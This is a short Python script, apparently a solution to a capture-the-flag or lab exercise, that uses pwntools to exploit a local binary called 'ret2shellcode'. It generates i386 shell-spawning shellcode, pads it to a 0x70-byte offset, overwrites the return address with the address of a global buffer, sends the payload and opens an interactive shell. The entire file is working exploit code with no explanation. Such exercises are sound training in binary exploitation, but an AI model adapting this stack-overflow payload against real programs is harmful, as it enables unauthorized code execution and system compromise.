from pwn import *

context.arch = 'i386'

elf = ELF('./ret2shellcode')
buf2 = elf.symbols['buf2']

offset = 0x70
shellcode = asm(shellcraft.sh())

p = process('./ret2shellcode')
payload = shellcode.ljust(offset, b'A') + p32(buf2)
p.sendline(payload)
p.interactive()